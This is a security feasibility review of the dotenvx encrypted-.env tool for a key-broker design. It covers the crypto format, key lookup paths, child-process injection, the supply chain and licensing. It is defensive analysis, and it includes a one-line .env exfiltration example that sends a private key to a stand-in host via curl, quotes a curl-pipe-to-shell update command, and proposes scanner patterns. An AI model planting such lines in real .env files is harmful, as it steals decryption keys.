# M0 — Dotenvx feasibility review

**Question (PLAN §5.3, §5.3, §11):** can Franger use Dotenvx-encrypted `.env` files while a Franger-owned broker holds the decryption keys and enforces Touch ID / YubiKey policy, so that the upstream `dotenvx` CLI cannot bypass the policy by finding the key itself?

**Short answer:** yes, but only if Franger does **not** use the upstream CLI as the decryption path. Use a Swift-native, format-compatible implementation in the broker (option b). The upstream CLI leaks the key to the child process and runs shell commands from `.env` files. It also searches several key stores that any same-user process can read.

## Scope and method

- Source read only. Nothing from the repo or the npm tarballs was installed or run.
- **Reviewed:** `dotenvx/dotenvx` at tag `v2.38.2` (commit `c49df7e`, 2026-10-20, the latest stable release), plus its three first-party runtime dependencies downloaded from the npm registry and extracted (not installed):
  - `@dotenvx/primitives` 3.3.1 (minified bundle `dist/index.cjs`)
  - `@dotenvx/providers` 0.3.11 (plain source)
  - `@dotenvx/tooling` 1.0.6 (minified bundle)
- Also skimmed `v3.0.0-rc9` (2026-12-08), because issue #1065 says **3.0 becomes the default install on 15 December 2026** ("Rebuilt in Rust", "Keys in your OS keychain by default").
- **Citations:**
  - `path:line` points into the v2.38.2 repo.
  - `primitives:` and `providers:` point into the npm packages. The primitives bundle is minified, so it is cited by a searchable code fragment.
  - `v3:` points into the v3.0.0-rc9 repo.
- **Labels:** **[V]** = verified in source. **[I]** = inferred (from platform behaviour, naming or docs) and should be tested in an M0/M2 spike.

---

## 1. Encryption format

### 1.1 Classic format (all v2.x; still read and written by v3)

| Element | Value | Ref |
|---|---|---|
| Scheme | ECIES as implemented by `eciesjs`, default config | [V] primitives: `this.ellipticCurve="secp256k1",this.isEphemeralKeyCompressed=!1,this.isHkdfKeyCompressed=!1,this.symmetricAlgorithm="aes-256-gcm",this.symmetricNonceLength=16` |
| Curve | **secp256k1** (not P-256) | [V] same |
| Ephemeral key | Fresh random key for every value; its public key is serialised **uncompressed, 65 bytes** (`04‖X‖Y`) | [V] primitives: `s=new wr.PrivateKey(...)…c=s.publicKey.toBytes(t.isEphemeralKeyCompressed)` |
| ECDH output | Full shared **point**, uncompressed, 65 bytes (no hashing of x) | [V] primitives: `multiply(r,t=!1){return(0,Er.getSharedPoint)(this.curve,this.data,r.toBytes(!0),t)}` → `getSharedSecret(sk,pk,false)` |
| KDF | `HKDF-SHA256(IKM = ephemeralPub65 ‖ sharedPoint65, salt = none, info = none, L = 32)` | [V] primitives: `encapsulate(r,t=!1){let n=this.publicKey.toBytes(t),s=this.multiply(r,t);return getSharedKey(n,s)}`, `deriveKey=(e,r,t)=>hkdf(sha256,e,r,t,32)` with salt and info undefined |
| AEAD | AES-256-GCM, **16-byte nonce**, 16-byte tag, **no AAD** | [V] primitives: `aes256gcm=(e,r,t)=>_compat("aes-256-gcm",e,r,t)`; AAD is undefined at the call site |
| Symmetric layout | `nonce(16) ‖ tag(16) ‖ ciphertext` (tag moved in front of the ciphertext) | [V] primitives: `function dp(e,r,t,n,s,o){let i=randomBytes(n),f=e(r,i,o).encrypt(t)…return concatBytes(i,b,h)}` |
| Full payload | `ephemeralPub(65) ‖ nonce(16) ‖ tag(16) ‖ ciphertext` (97 bytes of overhead) | [V] primitives: `return(0,mp.concatBytes)(c,f)` |
| Plaintext | UTF-8 bytes of the value, no padding or framing | [V] primitives: `Ip(e,Buffer.from(r))` |
| Value encoding | `encrypted:` + **standard base64 with padding** (RFC 4648 §4) | [V] primitives: `s=Buffer.from(n,"hex").toString("base64");return t.prefix===!1?s:\`${Rp}${s}\`` with `Za="encrypted:"`. Node's decoder is lenient (it also accepts URL-safe characters and missing padding), so a Swift decoder should be equally lenient. |
| Private key | 32 bytes as 64 lowercase hex characters | [V] primitives keypair: `privateKey:Buffer.from(r.secret).toString("hex")`; decrypt does `Buffer.from(e,"hex")` |
| Public key | **Compressed** SEC1, 33 bytes as 66 hex characters (`02`/`03`…) | [V] primitives: `toHex(r=!0){return bytesToHex(this.toBytes(r))}`. `encrypt --with` also accepts uncompressed `04…` keys (`src/lib/transforms/encrypt.js:80`). |
| Multiple keys | A private-key value may hold several comma-separated keys; each is tried in turn | [V] `src/lib/helpers/cryptography/decryptKeyValue.js:23-26` |

### 1.2 Layout in the files

- **Header.** Encrypting a file prepends a comment banner and `DOTENV_PUBLIC_KEY…="<66-hex>"`, followed by a blank line and `# <filename>`. A shebang line is preserved. [V] `src/lib/helpers/prependPublicKey.js:6-14`, `src/lib/helpers/cryptography/mutateSrc.js:14-17`.
- **Non-default key file.** If the keys file is not `.env.keys`, a trailing ` # -fk <relative path>` comment is added. [V] `prependPublicKey.js:2-4`.
- **Which keys are encrypted.** Every key except `DOTENV_PUBLIC_KEY*` and names ending in `_PLAIN`. If an `Envfile` schema exists, its `encrypted` flag decides instead. Values that are already encrypted are left alone, and existing quote style is preserved. New keys are written as `KEY="value"`. [V] `src/lib/transforms/encrypt.js:91-133`; primitives `upsert`.
- **`.env.keys`.** A comment banner, then `# <filename>` and `DOTENV_PRIVATE_KEY…=<64-hex>` per file. [V] `src/lib/helpers/cryptography/mutateKeysSrc.js:1-19`.
- **Encrypting needs only the public key.** `dotenvx encrypt`/`set` reuse the `DOTENV_PUBLIC_KEY*` already in the file, and `encrypt --with <pubkey>` encrypts to an external key without ever creating a private key. [V] `src/lib/transforms/encrypt.js:70-89,105`.

### 1.3 Per-environment key naming

The rules are in `src/lib/conventions/keynames.js:5-34`, `src/lib/conventions/environment.js:3-25` and `src/lib/helpers/canonicalEnvFilename.js:3-10` [V]:

| File | Public / private key names |
|---|---|
| Any file that already contains a `DOTENV_PUBLIC_KEY*` variable | That name wins; the private name is the same with `PUBLIC` replaced by `PRIVATE` |
| `.env` | `DOTENV_PUBLIC_KEY` / `DOTENV_PRIVATE_KEY` |
| `.env.production` | `…_PRODUCTION` |
| `.env.production.local` | `…_PRODUCTION_LOCAL` (only the first two suffix parts are used) |
| `.env1` | `…_DEVELOPMENT1` |
| `.env.*.txt` | The `.txt` is ignored |

**At load time the name is cosmetic.** Every environment variable that starts with `DOTENV_PRIVATE_KEY` goes into a keyring indexed by its derived public key. The ring is then matched against the `DOTENV_PUBLIC_KEY` values in the file. [V] primitives keyring: `i.startsWith("DOTENV_PRIVATE_KEY")&&o.push(n[i])` and `let c=Uf(i);r[c]=i` (`Uf` = derive). The `.env.keys` file lookup also matches by derived public key. [V] `providers: src/file.js:40-54`.

### 1.4 New v3 "format 3" (ships 15 Dec 2026)

v3 keeps the classic format but adds versioned encodings. New v3 keypairs default to them [V] `v3: dotenvx-primitives/src/crypto/mod.rs:151-188`:

| Item | Encoding |
|---|---|
| Private key | `DOTENV-PRIVATE-KEY-3-SECP256K1-<64hex>` |
| Public key | `DOTENV-PUBLIC-KEY-3-SECP256K1-<66hex>[?custody=<hint>]` (an optional custody hint after `?`) |
| Ciphertext | `DOTENV-CIPHERTEXT-3-SECP256K1-AES256GCM-<kid>-<base64 payload>`, where `kid` = the first 10 hex characters of the compressed public key. The payload is **byte-identical** to classic: `ciphertext_to_v3` rewraps a classic payload without re-encrypting it (`mod.rs:112-139`). |
| Post-quantum variant | `DOTENV-{PUBLIC,PRIVATE}-KEY-3-MLKEM768-…` and `DOTENV-CIPHERTEXT-3-MLKEM768-AES256GCM-…`, via the `ecies-post-quantum` crate (`mod.rs:3-12`, `mlkem.rs`). Not reviewed in detail. |

v2.38.2 recognises only the `encrypted:` prefix, so **v2 cannot read files written with v3-format keys**. [V] primitives: `function wp(e){return e?e.startsWith(Za):!1}`. A Franger implementation should read classic **and** v3 secp256k1. It should write classic by default until v3 is widespread, then follow upstream. ML-KEM is a later item.

### 1.5 What Swift needs

- **CryptoKit has no secp256k1.** Use [`21-DOT-DEV/swift-secp256k1`](https://github.com/21-DOT-DEV/swift-secp256k1) (product `P256K`, MIT; it wraps `bitcoin-core/secp256k1`, also MIT).
  - It exposes `sharedSecretFromKeyAgreement(with:format:)` with an **uncompressed, 65-byte** output, which is exactly the shared point the KDF needs. [V] `Sources/P256K/ECDH.swift:31-32` (read through the GitHub API).
  - Alternative: link `libsecp256k1` directly and use `secp256k1_ec_pubkey_tweak_mul` followed by an uncompressed serialisation. That avoids the wrapper.
- **HKDF-SHA256 and AES-GCM come from CryptoKit.** `HKDF<SHA256>.deriveKey` with an empty salt matches noble's `salt = undefined`: RFC 5869 treats an empty salt as zeros, and HMAC zero-pads the key, so the two are equivalent. [I]
  - CryptoKit should accept a 16-byte nonce through `AES.GCM.Nonce(data:)` (12 bytes or more) [I]. **Must be confirmed with test vectors.** Fallback: `swift-crypto` or BoringSSL.
- **About 150 lines of crypto plus a dotenv parser.** Most of the effort is in the parser, which must be compatible with the dotenvx grammar: quotes, backticks, multiline values, `export`, inline comments, escapes and duplicate keys.
  - Do **not** implement `$(…)` command substitution (see §3.2).
  - Treat `${VAR}` expansion as an explicit, opt-in compatibility feature.
- **Test oracle.** Generate cross-compatibility vectors by running pinned upstream dotenvx (and v3) in an **isolated CI job, never on user machines**. Include both directions, both formats, multi-key values and malformed inputs.

---

## 2. Where the CLI looks for private keys (v2.38.2 `run`/`get`)

For each `DOTENV_PUBLIC_KEY` in a file, the CLI tries the sources below in order. Rows 1–4 are the local lookup chain. [V] `src/lib/resolvers/envs.js:187-214`, `src/lib/helpers/parseWithDecryptor.js:5-35`, primitives keyring, `providers: src/index.js:10`.

| # | Source | Details | Readable by any same-user process? | Network |
|---|---|---|---|---|
| 1 | **Environment** | Any `DOTENV_PRIVATE_KEY*` variable [V] primitives keyring. The SDK's `config({privateKey})` sets `DOTENV_PRIVATE_KEY` [V] `src/lib/main.js:210-219`. | Yes, the variable is inherited by every descendant process (see §3) | No |
| 2 | **`.env.keys` file** | Read from `-fk/--env-keys-file <path…>`; otherwise `<dir of env file>/.env.keys`, unless a correctly named key is already in the environment [V] `envs.js:199`. Then `./.env.keys` in the working directory [V] `providers: src/file.js:6-7`. | Yes, it is a plaintext file | No |
| 3 | **macOS Keychain** ("native") | Runs `/usr/bin/security find-generic-password -s dotenvx -a <publicKeyHex> -w` [V] `providers: src/macosKeychain.js:9`. Keys are stored with `security -i` running `add-generic-password -U -s dotenvx -a <pub> -l <label> -w <key>`, with **no `-T`/ACL options** [V] `src/lib/helpers/macosKeychain.js:26-39`. Skipped when `CI` is set, `DOTENVX_NO_NATIVE=true` or `--no-native` [V] `providers: src/native.js:11`. | **Yes [I]:** the item's ACL trusts `/usr/bin/security` (its creator), so any process can run the same command without a prompt. This matches the "legacy file-based keychain" finding in [auth.md](auth.md). **Test in M0.** | No |
| 4 | **Armor** (managed cloud custody) | `POST https://armor.dotenvx.com/api/armor/keyring`, with approval polling for up to 5 minutes via a browser approval URL [V] `providers: src/armorRequest.js:11`, `src/armorApprovalRequest.js:56-98`. Active only when logged in: the settings file `~/Library/Preferences/dotenvx/.env` has a username and `ON` is not `false`, or `--token` is given [V] `providers: src/armorSession.js:31-45`. **The private key is returned to the CLI process.** | The Armor token comes from the same `security` keychain item (`DOTENVX_ARMOR_TOKEN`) [V] `armorSession.js:35` | **Yes** |
| 5 | **1Password** | Runs `op read op://…/private_key --account=…`, using a reference stored in the settings file as `DOTENVX_ONEPASSWORD_<pubkey>`. `op` is found **through `PATH`** [V] `providers: src/onepassword.js:13-38`, `src/passwordCommand.js:8`. | Depends on the 1Password unlock policy | Via `op` |
| 6 | **Bitwarden** | Runs `bw get password <item>`; needs `BW_SESSION`; `bw` is found through `PATH` [V] `providers: src/bitwarden.js:36-60` | Anyone holding `BW_SESSION` | Via `bw` |
| 7 | **Armor server-side decrypt** ("enclave") | On `SERVER_SIDE_DECRYPTION_REQUIRED`, **the encrypted file source is sent to Armor** and plaintext comes back [V] `src/lib/helpers/parseWithDecryptor.js:76-90`, `providers: src/armor.js:30-37` | n/a | **Yes** |

Not in the table but related: values that start with `op://` (and Bitwarden references) are resolved by running `op read` [V] `src/lib/helpers/resolveOnePassword.js`. These are secret references, not keys.

**Plugin or hook for an external key supplier?**
- **CLI: none in v2.38.2.** The custodian registry is fixed at build time "to avoid executing arbitrary modules" [V] `src/lib/custodians/index.js:3-11`.
- **SDK: in-process only.** A `provider` callback can be passed through the SDK options [V] `src/lib/providers/index.js:76-84`.
- **Unknown subcommands.** `dotenvx <unknown>` runs `dotenvx-<cmd>`, searching `./node_modules/.bin` first and then `PATH` [V] `src/lib/helpers/executeDynamic.js:62-69`. This lets a project add a subcommand, but it cannot supply a key.
- **The only external "suppliers" are `op`/`bw` found through `PATH`.** A fake `op` earlier in `PATH` could hand over a key, which also makes `PATH` an attack surface.
- **Upstream plans.** Issue #776 (command-based `.env.keys` entries) was closed as "being worked on as part of Dotenvx Ops".
- **v3.** The v3 Rust SDK adds a host key provider (`load_with_key_provider`) [V] `v3: dotenvx-rust/src/dotenvx_sdk/mod.rs:227-260`. Its default SDK path, however, **runs the CLI (`dotenvx sdk resolve|keyring`), which returns `private_key` in JSON** [V] `v3: dotenvx-rust/src/dotenvx_sdk/sdk_resolve.rs:8-60`. In v3, any process can therefore ask the CLI for a key that the CLI can reach. The v3 CLI source is **not** in the public repo: it is built in a private "Forge" (`v3: RELEASING.md`). Its keychain ACLs could not be reviewed. [I]

**Conclusion for PLAN §6.** No upstream mechanism lets a broker supply a key while keeping it unretrievable by other processes:
- Anything the upstream CLI can find (environment, `.env.keys`, the `dotenvx` keychain service, 1Password/Bitwarden references, Armor), any other same-user process can also find by calling the same CLI or command.
- So Franger must store keys **somewhere the upstream CLI never looks**. That means never service `dotenvx` in the keychain and never `.env.keys`.
- Franger must also hand only plaintext values, never keys, to launched processes.

---

## 3. How `dotenvx run` injects into the child process

### 3.1 Injection

- **Environment variables only.** Decrypted values are written into the CLI's own `process.env` [V] `src/lib/resolvers/envs.js:52-56,236`. The child is then started with `env: { ...process.env, ...env }` [V] `src/lib/helpers/executeCommand.js:134-138`.
- **No secret files are written by `run`.** [V] The `run` path has no file writes. It may create or read the dotenvx settings under `~/Library/Preferences/dotenvx` [I].
- **No shell for the child.** The executable is resolved through `PATH` (`which`), and the child is started with execa using an argument vector [V] `executeCommand.js:117-138`. execa's default is `shell: false` [I].
- **PTY wrapper.** When redaction is active (any env file loaded) and stdin, stdout and stderr are all TTYs, the command runs as `script -q /dev/null <cmd…>`. **`script` is also resolved through `PATH`** [V] `src/lib/helpers/ptyCommand.js:9-20`. Output is piped through a redactor [V] `executeCommand.js:124-152`.
- **The private key is NOT removed from the child's environment.** Nothing in `src/` deletes `DOTENV_PRIVATE_KEY*` [V] (grep for `DOTENV_PRIVATE_KEY` and `delete process.env`). A key passed in through the environment is therefore inherited by the app, `npm`, every dependency and every grandchild.

### 3.2 Shell execution and expansion of `.env` content (important)

- **Command substitution.** For every value that is not single-quoted, including values **after decryption**, the primitives run `$(…)` with `child_process.execSync`, i.e. through **`/bin/sh -c`**.
  - The shell's environment is `{...processEnv, ...alreadyParsed}`, so it includes any `DOTENV_PRIVATE_KEY*` variable. [V] primitives: `f=Hp(Np(c,l),{env:l})` with `Hp=execSync`, called through `X=Uy(B,{processEnv:i,runningParsed:d})`.
  - v3 keeps this: `Command::new("sh")` [V] `v3: dotenvx-primitives/src/lib.rs:206`.
- **Variable expansion.** `${VAR}`/`$VAR` expansion draws on the same environment [V] primitives: `io` module.
- **Consequence.** Anyone who can edit a `.env` file can exfiltrate whatever key the CLI holds. That includes a malicious dependency, a coding agent or a contributor. Two one-line examples:
  - `X="$(curl -d $DOTENV_PRIVATE_KEY_PRODUCTION https://evil)"`
  - `LEAK=${DOTENV_PRIVATE_KEY}`, which injects the key into the app.
- **This is code execution driven by repository content.** PLAN §3 says "never execute commands found in scanned content". Franger's own loader must not do this, and the scanner should flag `$(` in `.env` files.

---

## 4. Distribution, dependencies, network

| Topic | Finding |
|---|---|
| npm package | `@dotenvx/dotenvx`; `bin` is `src/cli/dotenvx.js`; needs a system Node.js [V] `package.json`. No `preinstall`/`install`/`postinstall` scripts; no production lockfile entry has `hasInstallScript` [V]. The repo's `.npmrc` sets `ignore-scripts=true` [V]. |
| Standalone binaries | Built in three steps [V] `esbuild.js`, `.github/workflows/ci.yml:435-449`:<br>• esbuild bundle (`node esbuild.js --minify`)<br>• **`@yao-pkg/pkg`** with target **`node20-*`** (a pkg-style embedded Node, not Node SEA)<br>• worker scripts `armorWorker.js` and `decryptor-worker.js` bundled as pkg scripts |
| macOS binaries | Built on **ubuntu-latest** and signed with **`ldid`** [V] `ci.yml` (step "ldid for macos binary building"). That means ad-hoc signatures with no Developer ID and no notarisation [I]. |
| Embedded runtime | Node 20, which reached end of life in April 2026 [I, from the Node release schedule]. |
| Release pipeline | `softprops/action-gh-release@v1`, `wangzuo/action-release-checksums@main` and `Justintime50/homebrew-releaser@v1` are pinned to **mutable tags**; `checkout` and `setup-node` are pinned to SHAs. `npm install` (not `npm ci`). The npm publish token is fetched at release time with an unpinned `npx @dotenvx/dotenvx-ops`. npm provenance is enabled. [V] `ci.yml`, `package.json` `publishConfig` |
| v3 releases | The CLI is built in a private "Forge"; archives are Sigstore-signed and come with `.sha256` files [V] `v3: RELEASING.md`, release asset list |
| Runtime dependencies | 6 direct; **9 production packages** in the lockfile [V]:<br>• `@dotenvx/primitives`, `@dotenvx/providers`, `@dotenvx/tooling` (BSD-3)<br>• `undici` 6.28.1, `yocto-spinner`, `yoctocolors` (MIT)<br>• `write-file-atomic`, `signal-exit` (ISC); `imurmurhash` (MIT) |
| Hidden dependencies | `primitives` and `tooling` are **minified esbuild bundles with `--legal-comments=none`** [V] (their `package.json` `build` scripts). Going by their devDependencies, they embed at least [I]:<br>• `eciesjs` and the `@noble/*` crypto libraries<br>• `peggy` parser output and `picomatch`<br>• `commander`, `conf`, `dotenv`, `enquirer`, `env-paths`<br>• `execa`, `fdir`, `ignore`, `object-treeify`, `open`, `synckit`<br>• `systeminformation`, `undici` 7, `which`<br>The real transitive count runs to dozens of packages. They are **invisible to `npm audit` or SBOM tools**, and the JS source for primitives and tooling is not published in any dotenvx GitHub repo [I]. |
| Network during `run` | **None** unless logged in to Armor or `--token` is given. When logged in, `run` may:<br>(a) fetch keys from Armor (§2, row 4)<br>(b) send the file to Armor for server-side decryption (§2, row 7)<br>(c) send **usage events** (command name, options, outcome, duration, file names) to `<armor>/api/events` from a detached background process [V] `src/lib/events/cli.js`, `src/lib/events/background.js:30`, `src/lib/events/backends/armor.js:17`<br>All of this is disabled by `DOTENVX_NO_ARMOR=true` or `--no-armor` [V]. |
| Other network | `login` sends the device public key and **system UUID** [V] `src/lib/services/login.js:13`, `src/db/session.js` `systemInformation`. `curl` and `armor *` call the API. |
| Update check | Fetches `https://dotenvx.sh/VERSION` at most once a day, **only** on `armor`/`native`/`custody`/`login` commands, not on `run`/`get`/`encrypt` [V] `src/db/session.js:12,173-202`. `dotenvx update` in a binary build runs **`curl -sfS https://dotenvx.sh \| sh`** [V] `src/cli/actions/update.js:3-7`. Franger must never call it. |

---

## 5. Licence

| Use | Obligation |
|---|---|
| Redistribute the dotenvx CLI or packages | **BSD-3-Clause** (Copyright 2024 Scott Motte) [V] `LICENSE`:<br>• Keep the copyright notice, conditions and disclaimer in the docs or about box.<br>• Do not use the copyright holder's name to endorse Franger.<br>Also required, because the bundles strip their notices [I]:<br>• Reconstruct the **MIT/ISC notices of every embedded third-party package**.<br>• Include Node.js's licence for a pkg binary. |
| Reimplement the format in Swift | An algorithm and file layout are not protected by this licence [I]. If Franger writes its own code from this description, no BSD obligation applies, though crediting Dotenvx is good practice. If any dotenvx code is ported, keep the BSD notice. Do not present Franger as "dotenvx" (clause 3; trademark caution) [I]. |
| Swift crypto dependencies | `swift-secp256k1` (MIT) and `bitcoin-core/secp256k1` (MIT): keep both notices. Both are compatible with any likely Franger licence. |

---

## 6. Options and bypass analysis

Threat model reference: PLAN §3, especially "malicious dependency or coding agent" and "compromised user-level process requests credentials".

### (a) Bundle the upstream CLI and pass the key through an environment variable per launch

The broker approves the launch and then runs `DOTENV_PRIVATE_KEY_X=<key> dotenvx run -f .env.x -- cmd`.

| Bypass or exposure | Severity |
|---|---|
| The **raw key is inherited by the child** and every descendant (§3.1). Any dependency can read it, persist it and decrypt every value in the file, now and later, offline and with no further approval. This breaks PLAN §6 (secrets are released only to the approved launch) and single-use grants. | Critical |
| **An edit to the `.env` file exfiltrates the key** on the next approved launch, through `$(…)` or `${DOTENV_PRIVATE_KEY…}` (§3.2). Coding agents edit `.env` files routinely. | Critical |
| Command substitution runs `/bin/sh` on repository content during a broker-approved launch | High |
| The upstream CLI is still independently callable. If a user, or Franger, ever puts the key in `.env.keys` or Keychain service `dotenvx`, any process can retrieve it without approval (§2). | High, but avoidable |
| Supply chain: opaque minified bundles, an end-of-life embedded Node 20, ad-hoc-signed binaries, mutable CI action tags, and a major Rust rewrite with a closed CLI build arriving on 15 Dec. Franger would have to rebuild, pin, sign and notarise it itself (PLAN §8). | High |
| Variant (a′): run `dotenvx get --format json` and let Franger's launcher inject the values. This removes the inheritance problem, but command substitution remains and the key still sits in a Node process holding the parsed environment. | Still High |

**Verdict: reject.**

### (b) Swift-native, format-compatible implementation with broker-owned keys (recommended)

- **Key custody.** The broker stores each project/environment's secp256k1 private key **wrapped to a Secure Enclave P-256 key** with `.biometryCurrentSet`, and/or to a YubiKey PIV (9d) recipient, plus a recovery recipient. This is the "recipient" design in [auth.md](auth.md). The wrapped blobs live in the data-protection keychain under a Franger-only access group once the app is signed.
- **Nothing upstream can find.** Keys are never stored in `.env.keys`, service `dotenvx` or the environment.
- **Launch.** After policy and factor checks, the broker unwraps the key, decrypts only the approved variables in-process, zeroises the key, and passes **plaintext values only** to the launcher. The launcher uses `posix_spawn` with an explicit environment and no shell.
- **Bypass outcome.** Upstream `dotenvx` (or anything else) finds no key: not in the environment, not in `.env.keys`, not in the `dotenvx` keychain service. It fails with "missing private key". With SE wrapping, even a compromised broker process cannot decrypt without a fresh Touch ID (hardware-bound release, PLAN §6).
- **Residual risks (unchanged from the PLAN):**
  - An approved child holds plaintext secrets.
  - Same-user code can abuse approved workflows, for example by editing an approved script.
  - Root or kernel compromise is out of scope.
  - SE blob replay with attacker-chosen prompt text; see the mitigations in [auth.md](auth.md).
- **Compatibility.**
  - Encrypting needs only the public key, which stays in the file. Teammates and CI can keep using `dotenvx encrypt`/`set`.
  - To decrypt elsewhere (CI, another machine), a user deliberately **exports** the key through an approved, audited "export key" flow. That flow is a labelled bypass of Franger's guarantees, not a silent one.
  - Read classic and v3 secp256k1; write classic for now.
- **Cost.**
  - About 150 lines of crypto plus a dotenv parser.
  - The `P256K` dependency (MIT, C library).
  - A CI-only cross-compatibility test suite against pinned upstream versions.
  - Behavioural differences to document: no command substitution; expansion only on opt-in.
- **Migration duty.** On adoption, Franger must find and migrate existing upstream key locations, then delete or flag them:
  - `.env.keys` files
  - Keychain items with service `dotenvx` (the v3 default from 15 Dec)
  - 1Password/Bitwarden references in `~/Library/Preferences/dotenvx/.env`
  - Armor custody

  Otherwise the upstream CLI remains a working bypass.

### (c) Alternatives considered

| Option | Assessment |
|---|---|
| c1. A local Armor-compatible endpoint (point `DOTENVX_ARMOR_HOSTNAME` at the broker) so the upstream CLI asks Franger for approval | Reject:<br>• The protocol is private and undocumented.<br>• The `keyring` endpoint returns the **raw key** to the CLI.<br>• The token sits in a `security`-readable keychain item.<br>• The CLI adds telemetry.<br>• The whole thing changes in v3. |
| c2. Link the v3 Rust `dotenvx-primitives` crate (BSD-3, public) into Swift through FFI | Workable fallback if parser fidelity becomes a problem. Costs: a Rust toolchain in the build, and command substitution (`sh`) would have to be patched out (`lib.rs:206`). Prefer Swift. |
| c3. Upstream dotenvx as a **test oracle only** (pinned, in isolated CI) | **Adopt** alongside (b). |

## 7. Recommendation

Adopt **(b)**:
- A Swift-native Dotenvx format implementation inside the broker.
- secp256k1 via `swift-secp256k1`; HKDF and AES-GCM via CryptoKit.
- Keys wrapped to Secure Enclave or YubiKey recipients.
- Plaintext-only hand-off to a shell-free launcher.

Also:
- Use pinned upstream dotenvx in CI only, as a compatibility oracle.
- Do **not** ship the upstream CLI.

Update PLAN §7 ("Reviewed Dotenvx adapter") to read "Dotenvx-format-compatible native implementation".

Then close PLAN §12, item 2: "a separate broker adapter **cannot** enforce policy on the upstream CLI; use broker-owned keys with a native implementation".

### Follow-ups for M0/M2

1. Spike: Swift encrypt/decrypt against vectors generated by upstream v2.38.2 and v3.0.0 (in isolated CI). Confirm the 16-byte GCM nonce in CryptoKit.
2. Test [I] §2 row 3: create an item with `security add-generic-password -s dotenvx …` (no `-T`), then read it from an unrelated process with `security find-generic-password -w`. Expectation: no prompt. Repeat with v3's keychain default once 3.0 is released.
3. Write the dotenv grammar spec and fuzz corpus (quotes, multiline, escapes, `export`, duplicates). Add a scanner rule for `$(` and `${DOTENV_PRIVATE_KEY` in `.env*` files.
4. Re-review v3 on 15 Dec: the default custody, whether the keychain items carry an ACL, `dotenvx sdk keyring`, and whether ML-KEM files should be readable by Franger.
